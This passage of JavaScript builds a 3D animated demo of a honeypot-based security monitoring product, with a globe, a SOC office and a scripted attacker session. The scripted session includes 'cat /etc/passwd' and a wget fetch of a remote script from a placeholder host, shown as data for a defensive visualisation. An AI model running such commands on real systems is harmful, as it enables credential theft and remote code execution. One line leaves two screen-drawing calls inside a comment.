      x.fillStyle = '#CBD5E1'; x.font = F(400, 14); x.fillText('185.220.101.45 · Brute Force · port 22', 320 * u, 210 * u); x.textAlign = 'left';
    }
  }
  s.tex.needsUpdate = true;
}
function simAlertScreen(s, mode) {
  if (s.key === mode) return; s.key = mode;
  const {c, x} = s, W = c.width, u = W / 400, F = (wt, px) => `${wt} ${px * u}px Poppins, sans-serif`;
  x.fillStyle = '#0B1220'; x.fillRect(0, 0, W, c.height); x.textBaseline = 'middle';
  if (mode === 'normal') { x.fillStyle = '#4ADE80'; x.font = F(600, 22); x.fillText('Monitoring…', 22 * u, 60 * u); x.fillStyle = '#94A3B8'; x.font = F(400, 15); x.fillText('No High-risk flows', 22 * u, 96 * u); }
  else {
    x.fillStyle = '#7F1D1D'; x.fillRect(0, 0, W, 54 * u); x.fillStyle = '#FECACA'; x.font = F(700, 21); x.fillText('HIGH RISK DETECTED', 18 * u, 28 * u);
    [['Attack type', 'Brute Force'], ['Target port', '22'], ['Source', '185.220.101.45 (DE)'], ['Risk score', '92 / 100 · RF'], ['Redirect', mode === 'investigate' ? 'done → Cowrie' : 'waiting for rule']].forEach(([k, v], i) => {
      x.fillStyle = '#94A3B8'; x.font = F(400, 14); x.fillText(k, 18 * u, (80 + i * 30) * u); x.fillStyle = k === 'Redirect' && mode === 'investigate' ? '#4ADE80' : '#E2E8F0'; x.font = F(600, 15); x.fillText(v, 140 * u, (80 + i * 30) * u);
    });
  }
  s.tex.needsUpdate = true;
}
const SIM_TERM = ['login as: root', 'password: ******', 'Access denied', 'login as: root', 'password: ******', 'Login accepted (decoy)',
  'root@svr04:~# uname -a', 'Linux svr04 3.2.0-4-amd64 x86_64', 'root@svr04:~# cat /etc/passwd', 'root:x:0:0:root:/root:/bin/bash',
  'root@svr04:~# wget http://203.0.113.9/x.sh', '(recorded by Cowrie, not executed)'];
function simTermScreen(s, n) {
  const key = 't' + n; if (s.key === key) return; s.key = key;
  const {c, x} = s, W = c.width, u = W / 400;
  x.fillStyle = '#05080F'; x.fillRect(0, 0, W, c.height); x.textBaseline = 'middle';
  x.fillStyle = '#3A2A12'; x.fillRect(0, 0, W, 26 * u); x.fillStyle = '#FBBF24'; x.font = `600 ${13 * u}px Poppins, sans-serif`; x.fillText('Cowrie · SIMULATED attacker session', 10 * u, 13 * u);
  x.font = `${12.5 * u}px "JetBrains Mono", monospace`;
  if (!n) { x.fillStyle = '#64748B'; x.fillText('Waiting for a redirected connection…', 10 * u, 46 * u); }
  SIM_TERM.slice(Math.max(0, n - 9), n).forEach((l, i) => { x.fillStyle = l.startsWith('root@') ? '#4ADE80' : l.includes('denied') ? '#F87171' : l.includes('accepted') ? '#FBBF24' : '#E2E8F0'; x.fillText(l, 10 * u, (44 + i * 20) * u); });
  s.tex.needsUpdate = true;
}

// ─── the five scenes ───
function simBuild() {
  const T = THREE, stage = $('sim-stage');
  const renderer = new T.WebGLRenderer({antialias: true});
  renderer.setPixelRatio(Math.min(2, devicePixelRatio));
  renderer.shadowMap.enabled = true; renderer.shadowMap.type = T.PCFSoftShadowMap;
  const scene = new T.Scene(), camera = new T.PerspectiveCamera(40, 1, 0.1, 300);
  const hemi = new T.HemisphereLight(0xffffff, 0x8193a8, 0.65); scene.add(hemi);
  const sun = new T.DirectionalLight(0xfff4e0, 0.7);
  sun.position.set(-14, 30, 18); sun.castShadow = true;
  Object.assign(sun.shadow.camera, {left: -26, right: 26, top: 20, bottom: -20, near: 1, far: 90});
  sun.shadow.mapSize.set(2048, 2048); sun.shadow.bias = -0.0005;
  scene.add(sun); scene.add(sun.target);
  Object.assign(SIM, {T, renderer, scene, camera, hemi, sun, mats: new Map(), geos: new Map(), anim: [], scenes: {}, current: null,
    cam: {pos: new T.Vector3(0, 20, 26), look: new T.Vector3(), yaw: 0, mul: 1}, free: {on: false, target: new T.Vector3(), dist: 10, yaw: 0, pitch: 0.5}});
  for (const [name, build, bg] of [['world', simWorld, 0x0a1628], ['building', simBuilding, 0xbfe3f7], ['office', simOffice, 0x1e293b], ['data', simData, 0x050b18], ['defence', simDefence, 0x050b16]]) {
    const g = new T.Group(); g.visible = false; scene.add(g);
    SIM.scenes[name] = {group: g, movers: [], bg, anim: [], tick: null, spawn: 0};
    SIM.anim = SIM.scenes[name].anim;   // animations registered while building belong to that scene
    build(g, SIM.scenes[name]);
  }
  stage.prepend(renderer.domElement);
  simInput(stage);
  new ResizeObserver(simResize).observe(stage);
  SIM.built = true;
  simGo(SIM.step);
}

// Scene 1: the Internet as a rotating globe; markers for the attacker, scanner and users, arcs to ReconHive (AWS ap-southeast-5, Malaysia)
const SIM_GEO = {attacker: [52.5, 13.4], scanner: [37.75, -97.8], scanner2: [-23.55, -46.63], japan: [35.68, 139.69], australia: [-33.87, 151.21], aws: [3.14, 101.69]};
function simWorld(g, sc) {
  const T = SIM.T, R = 6;
  const star = []; for (let i = 0; i < 600; i++) { const u = Math.random() * 2 - 1, a = Math.random() * Math.PI * 2, r = 60 + Math.random() * 40; star.push(new T.Vector3(Math.sqrt(1 - u * u) * Math.cos(a) * r, u * r, Math.sqrt(1 - u * u) * Math.sin(a) * r)); }
  g.add(new T.Points(new T.BufferGeometry().setFromPoints(star), new T.PointsMaterial({color: 0xffffff, size: 0.35, transparent: true, opacity: 0.8})));
  const globe = simGroup(g); sc.globe = globe;
  const map = simCanvas(2048, 1024);
  const draw = async () => {   // ocean, land and coastlines (same world atlas as the Attack Map)
    const x = map.x; x.fillStyle = '#2F7FD3'; x.fillRect(0, 0, 2048, 1024);
    x.strokeStyle = 'rgba(255,255,255,.08)'; x.lineWidth = 2;
    for (let i = 1; i < 12; i++) { x.beginPath(); x.moveTo(i * 2048 / 12, 0); x.lineTo(i * 2048 / 12, 1024); x.stroke(); }
    for (let i = 1; i < 6; i++) { x.beginPath(); x.moveTo(0, i * 1024 / 6); x.lineTo(2048, i * 1024 / 6); x.stroke(); }
    try {
      SIM.atlas ||= await d3.json('https://cdn.jsdelivr.net/npm/world-atlas@2/countries-110m.json');
      const path = d3.geoPath(d3.geoEquirectangular().fitSize([2048, 1024], {type: 'Sphere'}), x);
      x.beginPath(); path(topojson.feature(SIM.atlas, SIM.atlas.objects.countries));
      x.fillStyle = '#9FDC8F'; x.fill(); x.strokeStyle = '#6FBE6A'; x.lineWidth = 2; x.stroke();
    } catch (e) { /* offline: ocean only */ }
    map.tex.needsUpdate = true;
  };
  draw();
  simAdd(new T.Mesh(new T.SphereGeometry(R, 72, 48), new T.MeshStandardMaterial({map: map.tex, roughness: 0.85})), 0, 0, 0, globe, {noShadow: true});
  g.add(new T.Mesh(new T.SphereGeometry(R * 1.08, 48, 32), new T.MeshBasicMaterial({color: 0x7dd3fc, transparent: true, opacity: 0.13, side: T.BackSide})));   // atmosphere
  const ll = (lat, lon, h = 0) => { const a = lat * Math.PI / 180, b = lon * Math.PI / 180, r = R + h; return new T.Vector3(r * Math.cos(a) * Math.cos(b), r * Math.sin(a), -r * Math.cos(a) * Math.sin(b)); };
  sc.places = [];
  const place = (key, s = 0.42) => { const p = simGroup(globe); p.position.copy(ll(...SIM_GEO[key])); p.quaternion.setFromUnitVectors(new T.Vector3(0, 1, 0), p.position.clone().normalize()); p.scale.setScalar(s); sc.places.push(p); return p; };
  const ring = (p, color) => { const m = new T.Mesh(new T.RingGeometry(0.8, 1.0, 36), new T.MeshBasicMaterial({color, transparent: true, opacity: 0.7, side: T.DoubleSide})); m.rotation.x = -Math.PI / 2; m.position.y = 0.05; p.add(m); SIM.anim.push(t => { const k = 1 + (t * 0.8 % 1) * 1.2; m.scale.setScalar(k); m.material.opacity = 0.7 * (1 - (k - 1) / 1.2); }); };
  // attacker: hooded figure at a laptop, red beacon above
  const at = place('attacker'); ring(at, SIM_RISK.high);
  simBox(1.3, 0.08, 0.7, 0x475569, 0, 0.8, -0.5, at); simBox(0.9, 0.55, 0.05, 0x111827, 0, 1.15, -0.8, at);
  const atk = simChar(at, {top: 0x1f2937, bottom: 0x111827, hood: true, sit: true}); atk.root.position.set(0, -0.05, 0.05); atk.root.rotation.y = Math.PI;
  SIM.anim.push(t => { atk.armL.rotation.x = -1.15 + Math.sin(t * 13) * 0.08; atk.armR.rotation.x = -1.15 + Math.cos(t * 13) * 0.08; });
  const beacon = simAdd(new T.Mesh(new T.OctahedronGeometry(0.4), simMat(SIM_RISK.high, true)), 0, 3.0, 0, at, {glow: true});
  SIM.anim.push(t => { beacon.rotation.y = t * 1.5; beacon.position.y = 3.0 + Math.sin(t * 2) * 0.15; });
  simTag('Attacker · 185.220.101.45', SIM_RISK.high, at, 0, 4.2, 0).scale.multiplyScalar(1.7);
  // scanner: a radar dish that keeps turning
  const sn = place('scanner'); ring(sn, SIM_RISK.medium);
  simBox(0.9, 1.6, 0.9, 0x475569, 0, 0.8, 0, sn);
  const dish = simGroup(sn, 0, 1.8, 0); simAdd(new T.Mesh(new T.ConeGeometry(0.9, 0.4, 24, 1, true), new T.MeshStandardMaterial({color: SIM_RISK.medium, side: T.DoubleSide})), 0, 0.2, 0, dish).rotation.x = -1.1;
  SIM.anim.push(t => { dish.rotation.y = t * 1.4; });
  simTag('Scanner · USA', SIM_RISK.medium, sn, 0, 3.4, 0).scale.multiplyScalar(1.7);
  const sn2 = place('scanner2'); ring(sn2, SIM_RISK.medium);
  simBox(0.9, 1.6, 0.9, 0x475569, 0, 0.8, 0, sn2);
  const dish2 = simGroup(sn2, 0, 1.8, 0); simAdd(new T.Mesh(new T.ConeGeometry(0.9, 0.4, 24, 1, true), new T.MeshStandardMaterial({color: SIM_RISK.medium, side: T.DoubleSide})), 0, 0.2, 0, dish2).rotation.x = -1.1;
  SIM.anim.push(t => { dish2.rotation.y = -t * 1.2; });
  simTag('Scanner · Brazil', SIM_RISK.medium, sn2, 0, 3.4, 0).scale.multiplyScalar(1.7);
  // normal users
  [['japan', 'User · Japan'], ['australia', 'User · Australia']].forEach(([k, name]) => {
    const u = place(k); ring(u, SIM_RISK.low);
    simBox(1.1, 0.08, 0.6, 0x94a3b8, 0, 0.8, -0.45, u); simBox(0.7, 0.45, 0.05, 0x334155, 0, 1.1, -0.7, u);
    const f = simChar(u, {top: 0x16a34a, bottom: 0x334155, hair: 0x3b2417, sit: true}); f.root.position.set(0, -0.05, 0.05); f.root.rotation.y = Math.PI;
    simTag(name, SIM_RISK.low, u, 0, 3.0, 0).scale.multiplyScalar(1.7);
  });
  // ReconHive on AWS (ap-southeast-5, Kuala Lumpur): a small building, a cloud and a light beam
  const rh = place('aws', 0.36); rh.rotateY(Math.PI);   // windows face the camera when the globe tilts for the dive
  simBox(2.4, 1.8, 1.8, 0xf8fafc, 0, 0.9, 0, rh); simBox(2.6, 0.25, 2.0, 0x1e88d9, 0, 1.9, 0, rh);
  for (let c = 0; c < 3; c++) simBox(0.5, 0.36, 0.04, 0x7dd3fc, -0.7 + c * 0.7, 0.8, 0.91, rh, {glow: true});
  simSign('ReconHive', 2.0, 0.46, '#0B1220', '#7CC4FA', rh, 0, 1.42, 0.93, 0, 700);   // name on the front, readable during the dive
  simCloud(rh, 0, 3.2, 0, 0.7);
  const beam = simAdd(new T.Mesh(new T.CylinderGeometry(0.15, 0.4, 6, 16, 1, true), new T.MeshBasicMaterial({color: 0x38bdf8, transparent: true, opacity: 0.35, side: T.DoubleSide})), 0, 3, 0, rh, {noShadow: true});
  SIM.anim.push(t => { beam.material.opacity = 0.2 + Math.abs(Math.sin(t * 2)) * 0.25; });
  simTag('ReconHive · AWS EC2', 0x1e88d9, rh, 0, 5, 0).scale.multiplyScalar(1.2);
  // arcs over the globe from each source to ReconHive; packets ride on them
  const arc = (a, b) => { const A = ll(...SIM_GEO[a]).normalize(), B = ll(...SIM_GEO[b]).normalize(), h = 0.6 + A.angleTo(B) * 1.3, pts = [];
    for (let i = 0; i <= 48; i++) { const t = i / 48; pts.push(A.clone().lerp(B, t).normalize().multiplyScalar(R + 0.12 + h * Math.sin(Math.PI * t))); } return pts; };
  sc.routes = [['high', 'attacker'], ['medium', 'scanner'], ['medium', 'scanner2'], ['low', 'japan'], ['low', 'australia']].map(([risk, k]) => { const pts = arc(k, 'aws'); simDashed(globe, pts, SIM_RISK[risk]); return {risk, pts}; });
  const face = lon => -Math.PI / 2 - lon * Math.PI / 180;   // globe turn that brings this longitude to the camera
  sc.rot = {w_wide: null, w_attacker: face(13.4), w_follow: face(95), w_dive: face(101.69), w_enter: face(101.69), over: null};
  globe.rotation.y = face(40);
  const camDir = new T.Vector3(), n = new T.Vector3(), wp = new T.Vector3();
  sc.tick = (dt, step, el, shot) => {
    const target = sc.rot[shot];
    globe.rotation.x += ((shot === 'w_dive' || shot === 'w_enter' ? -Math.PI / 2 : 0) - globe.rotation.x) * Math.min(1, dt * 1.8);   // dive: roll Malaysia to the top
    if (target == null) globe.rotation.y += dt * 0.12;
    else { let d = (target - globe.rotation.y) % (Math.PI * 2); if (d > Math.PI) d -= Math.PI * 2; if (d < -Math.PI) d += Math.PI * 2; globe.rotation.y += d * Math.min(1, dt * 1.8); }
    sc.places.forEach(p => { p.getWorldPosition(wp); n.copy(wp).normalize(); camDir.copy(SIM.camera.position).sub(wp); p.visible = n.dot(camDir) > 0; });   // hide markers on the far side
    if ((sc.spawn -= dt) <= 0) { const r = sc.routes[Math.floor(Math.random() * sc.routes.length)]; simMover('world', r.pts, simPacketMesh(globe, SIM_RISK[r.risk], 0.18), 4); sc.spawn = 0.3; }
  };
  sc.shots = {w_wide: [simV(0, 3.6, 21.5), simV(0, 0.4, 0)], w_attacker: [simV(0, 9.5, 14.5), simV(0, 4.2, 3.2)], w_follow: [simV(3, 6, 19), simV(0, 1.6, 3)], w_dive: [simV(0.3, 7.15, 2.6), simV(0, 6.5, 0)], w_enter: [simV(0, 6.32, 0.45), simV(0, 6.3, -1)], over: [simV(0, 6, 25), simV(0, 0, 0)]};
}

// Scene 2: the ReconHive building exterior; packets flow in through the network gate where the sensor captures them
function simBuilding(g, sc) {
  const T = SIM.T;
  simBox(60, 0.4, 44, 0xa3d98f, 0, -0.2, 0, g, {noShadow: true});   // grass
  simBox(5, 0.05, 30, 0x8b9bb0, 0, 0.02, 9, g, {noShadow: true});   // road to the door
  for (let z = -2; z < 24; z += 2.4) simBox(0.2, 0.06, 1.1, 0xf8fafc, 0, 0.05, z, g, {noShadow: true});
  simBox(14, 0.06, 3, 0xcbd5e1, 0, 0.04, -4.2, g, {noShadow: true});   // plaza
  // main building
  simBox(16, 9, 9, 0xf1f5f9, 0, 4.5, -10, g);
  simBox(16.6, 0.5, 9.6, 0x1e88d9, 0, 9.25, -10, g);
  for (let r = 0; r < 3; r++) for (let c = 0; c < 7; c++) if (!(r === 0 && c === 3)) simBox(1.6, 1.5, 0.05, 0x7dd3fc, -6 + c * 2, 2.2 + r * 2.4, -5.48, g, {glow: true});
  simSign('ReconHive', 6, 1.1, '#0B1220', '#7CC4FA', g, 0, 8.1, -5.45, 0, 700);
  simSign('Security Operations · AWS EC2', 5.2, 0.45, '#0B1220', '#E2E8F0', g, 0, 7.25, -5.45);
  // entrance with sliding glass doors
  simBox(3.4, 3.2, 0.3, 0x334155, 0, 1.6, -5.5, g);
  const glass = new T.MeshStandardMaterial({color: 0xbae6fd, transparent: true, opacity: 0.75});
  sc.doorL = simBox(1.5, 2.8, 0.08, 0, -0.76, 1.4, -5.3, g, {mat: glass}); sc.doorR = simBox(1.5, 2.8, 0.08, 0, 0.76, 1.4, -5.3, g, {mat: glass});
  simBox(3.2, 2.8, 0.02, 0x0b1220, 0, 1.4, -5.42, g);   // dark interior behind the doors
  // roof: cloud infrastructure, antennas and running network lights
  simCloud(g, -4, 11.5, -10, 1.1); simCloud(g, 5, 12.2, -11, 0.9);
  [-6, 6].forEach(x => { simCyl(0.08, 0.08, 2, 0x94a3b8, x, 10.5, -9, g, 6); const l = simBall(0.18, 0xef4444, x, 11.6, -9, g, {glow: true}); SIM.anim.push(t => { l.material.emissiveIntensity = Math.sin(t * 3 + x) > 0 ? 1 : 0.2; }); });
  const roofLeds = []; for (let i = 0; i < 16; i++) roofLeds.push(simBox(0.5, 0.12, 0.1, 0, -7.5 + i, 9.55, -5.15, g, {mat: new T.MeshStandardMaterial({color: 0x38bdf8, emissive: 0x38bdf8})}));
  SIM.anim.push(t => roofLeds.forEach((l, i) => { l.material.emissiveIntensity = (Math.floor(t * 8) - i) % 16 === 0 ? 1.4 : 0.25; }));
  // network gate: a fibre conduit comes up the road into the packet-capture sensor next to the door
  simBox(0.5, 0.12, 22, 0x1e3a5f, 3.2, 0.08, 6, g);
  const sensor = simGroup(g, 3.2, 0, -4.6);
  simBox(1.6, 2.2, 1.2, 0x334155, 0, 1.1, 0, sensor);
  const scanRing = simAdd(new T.Mesh(new T.TorusGeometry(0.55, 0.06, 8, 24), simMat(0x38bdf8, true)), 0, 1.5, 0.62, sensor, {glow: true});
  SIM.anim.push(t => { scanRing.rotation.z = t * 2; scanRing.scale.setScalar(1 + Math.sin(t * 4) * 0.08); });
  for (let i = 0; i < 4; i++) simBox(0.22, 0.12, 0.04, 0x4ade80, -0.5 + i * 0.33, 0.6, 0.62, sensor, {glow: true});
  simSign('PACKET CAPTURE', 1.5, 0.3, '#1E88D9', '#ffffff', sensor, 0, 2.45, 0.61);
  // surroundings
  [[-9, -2], [9, -2], [-11, 4], [11, 5], [-7, 9], [8, 11], [-13, -6], [13, -5]].forEach(([x, z], i) => simTree(g, x, z, 1 + (i % 3) * 0.15));
  [[-3.4, 2], [3.4, 2], [-3.4, 10], [3.4, 10]].forEach(([x, z]) => { simCyl(0.07, 0.09, 3, 0x334155, x, 1.5, z, g, 8); simBall(0.25, 0xfef9c3, x, 3.1, z, g, {glow: true}); });
  simBox(2, 0.4, 0.6, 0x9a6b45, -5, 0.45, -2.6, g);   // bench
  const lane = [simV(3.2, 0.5, 22), simV(3.2, 0.5, -3.9)];
  sc.tick = (dt, step, el) => {
    const open = step === 1 && el > 5600;
    if (open && !sc.opened) simSfx('door'); sc.opened = open;
    sc.doorL.position.x += ((open ? -2.2 : -0.76) - sc.doorL.position.x) * Math.min(1, dt * 3);
    sc.doorR.position.x += ((open ? 2.2 : 0.76) - sc.doorR.position.x) * Math.min(1, dt * 3);
    if ((sc.spawn -= dt) <= 0) { simMover('building', lane, simPacketMesh(g, 0xffffff, 0.3), 6, {onPoint: (p, i) => { if (i === 1) simSfx('capture'); }}); sc.spawn = 0.4; }
  };
  sc.shots = {b_wide: [simV(16, 9, 20), simV(0, 3.5, -6)], b_sensor: [simV(9.5, 4.5, 4.5), simV(2.5, 1.6, -4.8)], b_door: [simV(0.5, 2.4, 3.5), simV(0, 1.7, -5.4)],
    b_enter: [simV(0, 1.7, -3.6), simV(0, 1.6, -8)], over: [simV(20, 14, 26), simV(0, 3, -4)]};
}

// Scene 3: the SOC office interior
function simOffice(g, sc) {
  const T = SIM.T;
  simBox(18, 0.2, 14, 0xd9c4a5, 0, -0.1, 0, g);   // wood floor
  for (let i = -8; i <= 8; i += 2) simBox(0.03, 0.01, 14, 0xc6ad88, i, 0.01, 0, g, {noShadow: true});
  simBox(18, 5, 0.3, 0xf1f5f9, 0, 2.5, -7, g);    // back wall
  simBox(0.3, 5, 14, 0xe2e8f0, -9, 2.5, 0, g);    // left wall
  simBox(0.3, 5, 14, 0xe2e8f0, 9, 2.5, 0, g);     // right wall
  simBox(18, 0.25, 0.32, 0x1e88d9, 0, 4.9, -6.98, g);
  for (let i = 0; i < 3; i++) { simBox(0.05, 2.0, 2.6, 0x93c5fd, 8.84, 2.6, -4 + i * 3.4, g, {glow: true}); simBox(0.08, 2.2, 0.12, 0x334155, 8.82, 2.6, -2.65 + i * 3.4, g); }   // windows
  for (let x = -5; x <= 5; x += 5) for (let z = -4; z <= 2; z += 6) simBox(2.2, 0.08, 0.7, 0xfefce8, x, 4.8, z, g, {glow: true, noShadow: true});   // ceiling lights
  sc.wall = simCanvas(1280, 760); simScreenMesh(sc.wall, 7, 3.3, g, 0, 2.8, -6.8);
  simSign('SECURITY OPERATIONS CENTRE', 4.6, 0.35, 'transparent', '#1E88D9', g, 0, 4.65, -6.84, 0, 700);
  const leds = [];
  for (let i = 0; i < 4; i++) { simBox(1.0, 2.6, 1.1, 0x1f2937, -8.2, 1.3, -5 + i * 1.3, g);   // server racks
    for (let r = 0; r < 6; r++) leds.push(simBox(0.03, 0.06, 0.6, 0, -7.69, 0.5 + r * 0.35, -5 + i * 1.3, g, {mat: new T.MeshStandardMaterial({color: 0x4ade80, emissive: 0x4ade80})})); }
  SIM.anim.push(t => leds.forEach((l, i) => { l.material.emissiveIntensity = Math.sin(t * 6 + i * 1.7) > 0.2 ? 1 : 0.15; }));
  // the analyst's workstation: three monitors (alert detail · dashboard · Cowrie session)
  simDesk(g, 0, -1.6, 4.0, 1.3);
  sc.alertScr = simCanvas(400, 240); sc.main = simCanvas(640, 380); sc.term = simCanvas(400, 240);
  simScreenMesh(sc.alertScr, 1.2, 0.72, g, -1.4, 1.42, -1.95, 0.35);
  simScreenMesh(sc.main, 1.45, 0.86, g, 0, 1.46, -2.05);
  simScreenMesh(sc.term, 1.2, 0.72, g, 1.4, 1.42, -1.95, -0.35);
  [-1.4, 0, 1.4].forEach(x => simBox(0.08, 0.5, 0.08, 0x334155, x, 1.05, -2.0, g));
  simBox(0.7, 0.03, 0.25, 0x334155, 0, 0.86, -1.2, g); simBox(0.12, 0.03, 0.18, 0x334155, 0.6, 0.86, -1.2, g);   // keyboard, mouse
  simBox(0.12, 0.16, 0.12, 0xffffff, -1.6, 0.92, -1.2, g);   // coffee
  simChair(g, 0, -0.4, 0, 0x1e3a5f);
  sc.redLight = new T.PointLight(0xff2d3d, 0, 7, 2); sc.redLight.position.set(0, 2.2, -1.2); g.add(sc.redLight);
  sc.analyst = simChar(g, {top: 0x1e3a5f, hair: 0x3b2417, longHair: true, skirt: true, badge: true, lashes: true, sit: true});
  sc.analyst.root.position.set(0, -0.08, -0.6); sc.analyst.root.rotation.y = Math.PI;
  // two more workstations (one with a colleague), plants, a meeting table, the door
  [[-4.6, 1.6], [4.6, 1.6]].forEach(([x, z], i) => {
    simDesk(g, x, z, 2.6, 1.1); const s = simCanvas(400, 240); simDash(s, 'normal'); simScreenMesh(s, 1.1, 0.66, g, x, 1.34, z - 0.4);
    simChair(g, x, z + 0.9, 0, 0x334155);
    if (i === 0) { const c = simChar(g, {top: 0x0f766e, bottom: 0x334155, hair: 0x111827, sit: true}); c.root.position.set(x, -0.08, z + 0.7); c.root.rotation.y = Math.PI;
      SIM.anim.push(t => { c.armL.rotation.x = -1.15 + Math.sin(t * 9) * 0.06; c.armR.rotation.x = -1.15 + Math.cos(t * 9) * 0.06; }); }
  });
  [[-7.8, 5.6], [7.8, -6.2], [7.8, 5.6]].forEach(([x, z]) => { simBox(0.6, 0.6, 0.6, 0xf8fafc, x, 0.3, z, g); simBox(0.75, 0.9, 0.75, 0x22c55e, x, 1.05, z, g); simBox(0.45, 0.45, 0.45, 0x16a34a, x, 1.7, z, g); });
  simBox(2.6, 0.08, 1.4, 0xf1f5f9, -4.2, 0.78, -4.6, g); simCyl(0.1, 0.1, 0.78, 0x94a3b8, -4.2, 0.39, -4.6, g, 8);
  simBox(1.6, 3, 0.1, 0x8b5a2b, 6.6, 1.5, 7, g);
  sc.tick = (dt, step, el) => {
    const mode = step === 7 ? 'investigate' : step === 2 && el > 3600 ? 'alert' : 'normal', prompt = step === 2 && el > 5700;
    if (mode !== sc.lastMode) { if (mode === 'alert') simSfx('alarm'); sc.lastMode = mode; }
    if (prompt && !sc.prompted) { sc.prompted = true; simSfx('blip'); } else if (!prompt) sc.prompted = false;
    simDash(sc.wall, mode); simDash(sc.main, prompt ? 'prompt' : mode);
    sc.redLight.intensity = mode === 'alert' && step === 2 ? 0.6 + Math.abs(Math.sin(el / 260)) * 1.4 : Math.max(0, sc.redLight.intensity - dt * 3);   // red warning glow simAlertScreen(sc.alertScr, mode); simTermScreen(sc.term, step === 7 ? SIM_TERM.length : 0);
    const a = sc.analyst, alertNow = step === 2 && el > 3800 && el < 5300, clickNow = step === 2 && el >= 5300, faceNow = step === 7 && el > 6000, tt = el / 1000;   // faceNow: mission complete, she turns and waves
    a.body.rotation.y += ((alertNow || faceNow ? 0.5 : 0) - a.body.rotation.y) * Math.min(1, dt * 3);   // turns to the alert screen
    a.body.rotation.x += ((step === 7 ? 0.1 : 0) - a.body.rotation.x) * Math.min(1, dt * 3);  // leans in to investigate
    a.head.rotation.x = step === 7 ? Math.sin(tt * 1.4) * 0.06 : 0;
    const typing = !alertNow && !clickNow && step !== 7;
    if (typing && (step === 2) && Math.random() < dt * 9) simSfx('type');
    a.head.rotation.y = alertNow ? 0.25 : 0;
    a.armL.rotation.x = -1.15 + (typing ? Math.sin(tt * 11) * 0.07 : 0);
    a.armR.rotation.x = faceNow ? -2.7 + Math.sin(tt * 7) * 0.35 : clickNow ? -1.25 + (el > 5600 && el < 5800 ? 0.15 : 0) : alertNow ? -1.7 + Math.sin(tt * 3) * 0.1 : -1.15 + (typing ? Math.cos(tt * 11) * 0.07 : 0);
  };
  sc.shots = {o_enter: [simV(7.5, 3.4, 9.5), simV(0, 1.6, -2)], o_desk: [simV(1.6, 2.3, 1.6), simV(0, 1.4, -2)], o_alert: [simV(2.4, 3.1, 1.3), simV(-0.6, 1.4, -1.9)], o_face: [simV(-3.1, 2.15, -1.5), simV(-0.2, 1.4, -0.7)],
    o_monitor: [simV(0, 1.48, -1.25), simV(0, 1.46, -2.05)], o_review: [simV(-2.8, 2.8, 1.8), simV(0, 1.4, -2)], o_wide: [simV(6, 5.5, 8), simV(0, 1.8, -2.5)], over: [simV(8, 9, 11), simV(0, 1.5, -2)]};
}

// Holographic panel: a transparent glowing screen floating in the data world
function simHolo(parent, w, h, x, y, z, ry = 0, cw = 768) {
  const c = simCanvas(cw, Math.round(cw * h / w));
  const m = new SIM.T.Mesh(new SIM.T.PlaneGeometry(w, h), new SIM.T.MeshBasicMaterial({map: c.tex, transparent: true, side: SIM.T.DoubleSide, depthWrite: false}));
  m.position.set(x, y, z); m.rotation.y = ry; parent.add(m);
  const frame = new SIM.T.LineSegments(new SIM.T.EdgesGeometry(new SIM.T.PlaneGeometry(w, h)), new SIM.T.LineBasicMaterial({color: 0x38bdf8, transparent: true, opacity: 0.7}));
  m.add(frame);
  return c;
}
function simHoloBg(c, title) {   // shared look of every holographic panel
  const {c: cv, x} = c, W = cv.width, H = cv.height;
  x.clearRect(0, 0, W, H);
  x.fillStyle = 'rgba(8,24,48,.78)'; x.fillRect(0, 0, W, H);
  x.fillStyle = 'rgba(56,189,248,.18)'; x.fillRect(0, 0, W, 52);
  x.fillStyle = '#7DD3FC'; x.font = '600 26px Poppins, sans-serif'; x.textBaseline = 'middle'; x.fillText(title, 20, 27);
}

// Scene 4: the data world inside the computer: a dark processing hall; packets → capture gate → feature extraction → Random Forest → risk lanes
function simData(g, sc) {
  const T = SIM.T;
  simBox(80, 0.2, 50, 0x050b16, 0, -0.1, 0, g, {noShadow: true});
  const grid = new T.GridHelper(80, 80, 0x0f2f55, 0x0a1d36); grid.position.y = 0.01; g.add(grid);
  const edge = new T.MeshBasicMaterial({color: 0x38bdf8});
  const plat = (x, z, w, d) => { simBox(w, 0.16, d, 0x0c1a2e, x, 0.08, z, g, {r: 0.04});
    [[0, d / 2, w, 0.03], [0, -d / 2, w, 0.03], [w / 2, 0, 0.03, d], [-w / 2, 0, 0.03, d]].forEach(([a, b, ww, dd]) => simBox(ww, 0.02, dd, 0, x + a, 0.17, z + b, g, {mat: edge, noShadow: true})); };
  const line = (a, b) => { const m = simBox(a.distanceTo(b), 0.03, 0.12, 0, (a.x + b.x) / 2, 0.18, (a.z + b.z) / 2, g, {mat: edge, noShadow: true}); m.rotation.y = -Math.atan2(b.z - a.z, b.x - a.x); };
  const S = {portal: simV(-16, 0, 0), capture: simV(-10, 0, 0), features: simV(-3, 0, -2.5), core: simV(5, 0, 0), lanes: simV(13, 0, 0)};
  plat(-16, 0, 3.6, 3.6); plat(-10, 0, 4.4, 4.4); plat(-3, -2.5, 6, 4.6); plat(5, 0, 6.6, 6.6); plat(13.5, 0, 6.4, 7.6);
  line(S.portal, S.capture); line(S.capture, S.features); line(S.features, S.core); line(S.core, S.lanes);
  const label = (text, x, z, ry = 0) => simSign(text, 3.6, 0.32, 'transparent', '#7DD3FC', g, x, 0.19, z, ry, 600).rotation.x = -Math.PI / 2;
  // portal: a thin ring of light where traffic enters
  const ring = simAdd(new T.Mesh(new T.TorusGeometry(1.4, 0.025, 8, 64), new T.MeshBasicMaterial({color: 0x38bdf8, transparent: true, opacity: 0.8})), -16, 1.8, 0, g, {noShadow: true}); ring.rotation.y = Math.PI / 2;
  const disk = simAdd(new T.Mesh(new T.CircleGeometry(1.35, 48), new T.MeshBasicMaterial({color: 0x38bdf8, transparent: true, opacity: 0.12, side: T.DoubleSide})), -16, 1.8, 0, g, {noShadow: true}); disk.rotation.y = Math.PI / 2;
  SIM.anim.push(t => { disk.material.opacity = 0.08 + Math.abs(Math.sin(t * 1.5)) * 0.1; });
  label('INGRESS', -17.8, 1.5);
  // capture gate: slim metal frame with a scanning light plane
  [-1.5, 1.5].forEach(z => simBox(0.18, 2.6, 0.18, 0x1e293b, -10, 1.3, z, g));
  simBox(0.22, 0.18, 3.2, 0x1e293b, -10, 2.6, 0, g); simBox(0.24, 0.04, 3.0, 0, -10, 2.5, 0, g, {mat: edge, noShadow: true});
  const scan = simBox(0.02, 2.3, 2.8, 0, -10, 1.3, 0, g, {mat: new T.MeshBasicMaterial({color: 0x38bdf8, transparent: true, opacity: 0.18}), noShadow: true});
